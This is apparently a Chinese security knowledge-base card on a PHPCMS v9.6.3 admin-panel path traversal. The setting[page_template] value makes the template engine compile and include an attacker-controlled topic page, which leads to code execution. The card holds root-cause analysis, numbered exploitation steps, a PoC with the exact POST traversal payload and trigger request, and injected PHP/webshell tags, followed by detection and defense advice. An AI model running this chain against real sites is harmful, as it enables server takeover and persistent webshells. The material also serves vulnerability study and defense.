---
id: web-php-rce-phpcms-category-page-template-traversal-compile-include
title: PHPCMS v9.6.3 后台栏目 setting[page_template] 路径穿越：把可控 HTML 当模板编译并 include 实现 Getshell
type: scenario
domain: web
path: web/php/rce
technique: phpcms-page-template-traversal-compile-include-rce
tags:
- php
- phpcms
- cms
- rce
- path-traversal
- template
- include
- backend
- php-tag
cve: []
affected_versions: PHPCMS v9.6.3（原文标题所述版本）
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1359
  verified_at: '2026-12-17T12:19:38+08:00'
  notes: 已对照原文与10张图片核对：setting[page_template] 入库不设防、template()/template_compile() 拼路径不过滤、专题 HTML 植入 PHP 标签、catid=15 栏目列表页触发 getshell 链与源码片段一致；affected_versions 按原文标题 v9.6.3 保留并注明；confidence medium（原文手工抓包复现、html/special 生成路径需按站点确认）；未在本库复现。
url: /docs/web/php/rce/web-php-rce-phpcms-category-page-template-traversal-compile-include/
draft: false
kb_aliases:
- PHPCMS 栏目模板 getshell
- setting[page_template] 注入
- PHPCMS page_template 路径穿越
- PHPCMS 模板编译 include
- PHPCMS 后台 getshell
---

## 一句话结论

PHPCMS v9.6.3 后台添加栏目时 `setting[page_template]` 未经处理直接入库，内容页渲染时 `$template = $setting['page_template']` 被原样传给 `include template('content', $template)`；`template()`/`template_compile()` 用 `templates/<style>/<module>/<template>.html` 与 `caches_template/.../<template>.php` 拼路径且不校验 `../`，把 `page_template` 设为 `../../../html/special/xxx/index` 指向一个可植入 `<?php ... ?>` 的控制 HTML 文件（专题页），访问对应栏目页即编译并 include，PHP 代码执行 Getshell。

## 原理

- **入库不设防**：`modules/admin/category.php` 添加栏目时 `$setting = $_POST['setting'];` 直接取用，最后 `$_POST['info']['setting'] = array2string($setting);` 后 `$this->db->insert($_POST['info'], true)`——`setting[page_template]` 可由 POST 任意指定并入库。
- **出库直进模板名**：`modules/content/index.php` 与 `modules/content/classes/html_class.php` 中 `$template = $setting['page_template'] ? $setting['page_template'] : 'page';` → `include template('content',$template);`。
- **template() 拼路径无过滤**（`libs/functions/globals.func.php`）：`$compiledtplfile = PHPCMS_PATH.'caches/caches_template/'.$style.'/'.$module.'/'.$template.'.php'`；若 `PC_PATH.'templates/'.$style.'/'.$module.'/'.$template.'.html'` 存在且编译缓存不存在/过期，则调用 `$template_cache->template_compile($module, $template, $style)`；否则回退 default 风格同样拼路径。
- **template_compile()**：`$content = @file_get_contents($tplfile)` 读入按 `$template` 拼出的 `.html`；`$filepath = CACHE_PATH.'caches_template/'.$style.'/'.$module.'/'`，不存在则 `mkdir(...,0777,true)`；`$compiledtplfile = $filepath.$template.'.php'; $content = $this->template_parse($content); file_put_contents($compiledtplfile, $content);` 之后被 include。
- **路径穿越**：`$template = ../../../html/special/xxx/index` 时，`templates/default/content/../../../html/special/xxx/index.html` 恰好穿越回网站根下的 `html/special/xxx/index.html`（专题生成目录，专题横幅等字段写入的静态 HTML 可控），`template_compile` 读入它并写出同名 `.php` 编译缓存，include 时其中的 `<?php ... ?>` 被执行。
- **可控 HTML 来源**：后台「内容 → 专题 → 添加专题」的专题横幅等字段可填 `<?php phpinfo();?>`，生成的静态页面 HTML 中 `<img src="<?php phpinfo();?>" width="954" />` 原样保留 PHP 代码（原文源码截图），即可作为被穿越读入的模板源。
- **为什么成立**：模板名来自数据库配置，`template()`/`template_compile()` 未做 basename/白名单校验，`../` 穿越生效；模板编译只做标签解析不剥离 PHP 标签，编译缓存为 `.php` 且会被 include。

## 触发条件

- 拥有 PHPCMS v9.6.3 后台栏目管理权限（管理员可添加/编辑栏目并提交 `setting[...]`）。
- 站点存在可控且含 PHP 代码的 HTML 文件（如专题静态页）且路径可算。
- 目标栏目为可正常访问列表页的类型（原文用「单网页」栏目，如 catid=15）；`templates/`、`caches_template/` 可写。

## 利用步骤

1. 后台「内容 → 专题 → 添加专题」：专题横幅填 `<?php phpinfo();?>`（或写 Webshell 的 PHP 代码），专题生成目录设 `xxx`，生成静态专题页 HTML（路径如 `/html/special/xxx/index.html`，以站点实际生成目录为准）。
2. 后台「内容相关设置 → 管理栏目 → 添加栏目」：填栏目名（如 exp12）、类型选「单网页」等，在 Burp 抓包中向 POST 体加 `setting[page_template]=../../../html/special/xxx/index`（原文以 Burp 修改 `info[catname]=exp12 ... setting[page_template]=../../../html/special/xxx/index ... type=1&dosubmit=1&pc_hash=...` 提交）。
3. 提交成功后在栏目列表找到新栏目 catid（原文为 15）。
4. 访问 `http://target/phpcms_v9.6.3_UTF8/install_package/index.php?m=content&c=index&a=lists&catid=15`：`template('content', '../../../html/special/xxx/index')` 读到专题 HTML → template_compile 编译写入缓存 → include → `<?php ... ?>` 执行（phpinfo/getshell）。
5. 将专题里的 PHP 换成写 Webshell 代码即可持久化。

## PoC

```text
# 1) 添加栏目时在 POST 中注入 setting[page_template]（需后台 Cookie + pc_hash）
POST /phpcms_v9_6.3_UTF8/install_package/index.php?m=admin&c=category&a=add HTTP/1.1
Content-Type: application/x-www-form-urlencoded

info[parentid]=0&info[catname]=exp12&batch_add=&info[catdir]=exp12&info[ismenu]=1&setting[ishtml]=0&category_php_ruleid=6&category_html_ruleid=1&setting[template_list]=default&setting[page_template]=../../../html/special/xxx/index&type=1&dosubmit=1&pc_hash=<pc_hash>

# 2) 触发：访问该栏目列表页
GET /phpcms_v9_6.3_UTF8/install_package/index.php?m=content&c=index&a=lists&catid=15 HTTP/1.1

# 3) 可控 HTML 来源：专题横幅字段填 <?php phpinfo();?>，生成 html/special/xxx/index.html 内含 <img src="<?php phpinfo();?>" .../>
```

说明：原文用 Burp 抓包后手工加 `setting[page_template]` 字段，命中 `a=lists&catid=15` 后 Getshell（源码截图显示编译出的 HTML 含 `<?php phpinfo();?>`）；未在本库环境复跑，`html/special/xxx/index.html` 的准确生成路径需按站点专题设置确认。

## 变体与关联

- 同 CMS 另一处后台 Getshell（block 碎片模板 template 写入缓存 include）：[[web-php-rce-phpcms-block-template-cache-write-include]]。
- 其它「模板名可控 → 编译/包含 → 执行」卡：[[web-php-file-inclusion-pbootcms-tag-tagstpl-parser-doublewrite]]、[[web-php-file-inclusion-metinfo-admin-route-loadtemp-dofetch-compile-include-rce]]、[[web-php-file-inclusion-wordpress-page-template-path-traversal]]、[[web-php-rce-discuzml-language-cookie-template-cache-code-injection]]。
- 变体：`page_template` 穿越到任意含 PHP 标签的可控文件（上传的图片马、缓存/日志文件等）也可；若数据库写入点被过滤，可改找其它能写入 setting 的接口（栏目的扩展设置等）。

## 检测与防御

- 检测：`setting[page_template]` 等模板名参数含 `../`、绝对路径或非常规模板名；后台栏目添加请求出现 `<?php`；`caches_template` 下出现异常 `.php` 或指向 Web 根其它目录的编译文件；访问栏目页后出现 phpinfo/webshell 行为。
- 防御：对模板名做白名单/`basename()` 校验，禁止 `..` 与 `/`；专题横幅等输出到 HTML 的字段做 HTML 转义（`htmlspecialchars`），禁止写入 `<?php` 标签；`template_compile` 目标目录做 realpath 边界检查；后台最小权限与审计；及时升级 PHPCMS。
